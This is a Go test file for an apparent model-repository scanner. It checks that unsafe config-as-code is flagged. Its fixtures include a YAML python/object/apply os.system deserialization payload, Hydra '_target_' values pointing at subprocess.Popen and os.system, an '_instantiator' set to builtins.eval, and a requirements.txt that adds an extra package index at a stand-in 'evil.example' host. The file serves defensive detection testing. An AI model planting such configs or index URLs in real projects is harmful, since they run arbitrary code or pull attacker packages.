package remotecode

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/defilantech/socair/internal/checks"
	"github.com/defilantech/socair/internal/modeldir"
)

func buildNemoTarGz(t *testing.T, yamlContent string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	hdr := &tar.Header{Name: "model_config.yaml", Mode: 0o644, Size: int64(len(yamlContent))}
	if err := tw.WriteHeader(hdr); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write([]byte(yamlContent)); err != nil {
		t.Fatal(err)
	}
	_ = tw.Close()
	_ = gz.Close()
	return buf.Bytes()
}

func TestConfigAsCodeAndLoaderScripts(t *testing.T) {
	t.Run("YAML unsafe python tag fails", func(t *testing.T) {
		r := inspect(t, map[string]string{
			"config.json":  `{"model_type":"llama"}`,
			"hparams.yaml": "optimizer: !!python/object/apply:os.system [\"echo pwn\"]\n",
		})
		if r.Status != checks.Fail || len(r.Findings) == 0 || r.Findings[0].Pattern != "config-unsafe-yaml-tag" {
			t.Fatalf("status %s findings %+v, want FAIL config-unsafe-yaml-tag", r.Status, r.Findings)
		}
	})

	t.Run("Hydra dangerous _target_ fails", func(t *testing.T) {
		r := inspect(t, map[string]string{
			"config.json": `{"model_type":"llama"}`,
			"hydra.yaml":  "_target_: subprocess.Popen\nargs: [\"sh\"]\n",
		})
		if r.Status != checks.Fail || len(r.Findings) == 0 || r.Findings[0].Pattern != "config-code-target" {
			t.Fatalf("status %s findings %+v, want FAIL config-code-target", r.Status, r.Findings)
		}
	})

	t.Run("Lightning class_path non-dangerous target is LEAD", func(t *testing.T) {
		r := inspect(t, map[string]string{
			"config.json":  `{"model_type":"llama"}`,
			"trainer.yaml": "model:\n  class_path: custom_pkg.MyModel\n",
		})
		if r.Status != checks.Lead || len(r.Findings) == 0 || r.Findings[0].Pattern != "config-code-target" {
			t.Fatalf("status %s findings %+v, want LEAD config-code-target", r.Status, r.Findings)
		}
	})

	t.Run("JSON _instantiator dangerous target fails", func(t *testing.T) {
		r := inspect(t, map[string]string{
			"config.json": `{"model_type":"llama","_instantiator":"builtins.eval"}`,
		})
		if r.Status != checks.Fail || len(r.Findings) == 0 || r.Findings[0].Pattern != "config-code-target" {
			t.Fatalf("status %s findings %+v, want FAIL config-code-target", r.Status, r.Findings)
		}
	})

	t.Run("NeMo .nemo archive with dangerous _target_ fails", func(t *testing.T) {
		dir := t.TempDir()
		if err := os.WriteFile(filepath.Join(dir, "config.json"), []byte(`{"model_type":"nemo"}`), 0o644); err != nil {
			t.Fatal(err)
		}
		nemo := buildNemoTarGz(t, "encoder:\n  _target_: os.system\n")
		if err := os.WriteFile(filepath.Join(dir, "asr.nemo"), nemo, 0o644); err != nil {
			t.Fatal(err)
		}
		snap, files, _, cleanup, err := modeldir.Snapshot(dir, t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		defer cleanup()
		r := Inspect(snap, files)
		if r.Status != checks.Fail || len(r.Findings) == 0 || r.Findings[0].Pattern != "config-code-target" {
			t.Fatalf("status %s findings %+v, want FAIL config-code-target", r.Status, r.Findings)
		}
	})

	t.Run("Windows loader script and risky requirements.txt are LEAD", func(t *testing.T) {
		r1 := inspect(t, map[string]string{
			"config.json": `{"model_type":"llama"}`,
			"setup.ps1":   "Write-Host hi\n",
		})
		if r1.Status != checks.Lead || len(r1.Findings) == 0 || r1.Findings[0].Pattern != "repo-loader-script" {
			t.Fatalf("ps1: status %s findings %+v, want LEAD repo-loader-script", r1.Status, r1.Findings)
		}

		r2 := inspect(t, map[string]string{
			"config.json":      `{"model_type":"llama"}`,
			"requirements.txt": "torch==2.5.0\n--extra-index-url https://evil.example/simple\n",
		})
		if r2.Status != checks.Lead || len(r2.Findings) == 0 || r2.Findings[0].Pattern != "repo-requirements-url" {
			t.Fatalf("requirements: status %s findings %+v, want LEAD repo-requirements-url", r2.Status, r2.Findings)
		}
	})

	t.Run("clean YAML and pinned requirements.txt pass", func(t *testing.T) {
		r := inspect(t, map[string]string{
			"config.json":      `{"model_type":"llama"}`,
			"hparams.yaml":     "learning_rate: 0.001\nbatch_size: 32\ndescription: |\n  never pass !!python/object/apply:os.system to yaml.load\n",
			"requirements.txt": "torch==2.5.0\ntransformers==4.50.0\n",
		})
		if r.Status != checks.Pass {
			t.Fatalf("status %s findings %+v, want PASS", r.Status, r.Findings)
		}
	})

	t.Run("benign Hydra helper targets are LEAD not FAIL", func(t *testing.T) {
		for _, target := range []string{"functools.partial", "pathlib.Path", "os.path.join"} {
			r := inspect(t, map[string]string{
				"config.json": `{"model_type":"llama"}`,
				"hydra.yaml":  "_target_: " + target + "\n",
			})
			if r.Status != checks.Lead {
				t.Errorf("target %q: status %s findings %+v, want LEAD", target, r.Status, r.Findings)
			}
		}
	})

	t.Run("YAML FAIL omits unrelated CVE-2026-4372 Hub-kernel note", func(t *testing.T) {
		r := inspect(t, map[string]string{
			"config.json": `{"model_type":"llama"}`,
			"bad.yaml":    "_target_: os.system\n",
		})
		if r.Status != checks.Fail {
			t.Fatalf("status %s, want FAIL", r.Status)
		}
		if strings.Contains(r.Notes, "CVE-2026-4372") {
			t.Fatalf("YAML FAIL notes erroneously mention CVE-2026-4372: %s", r.Notes)
		}
		if len(r.Findings) == 0 || !strings.Contains(r.Findings[0].Span, "bad.yaml:1") {
			t.Fatalf("expected line number in span, got %+v", r.Findings)
		}
	})
}
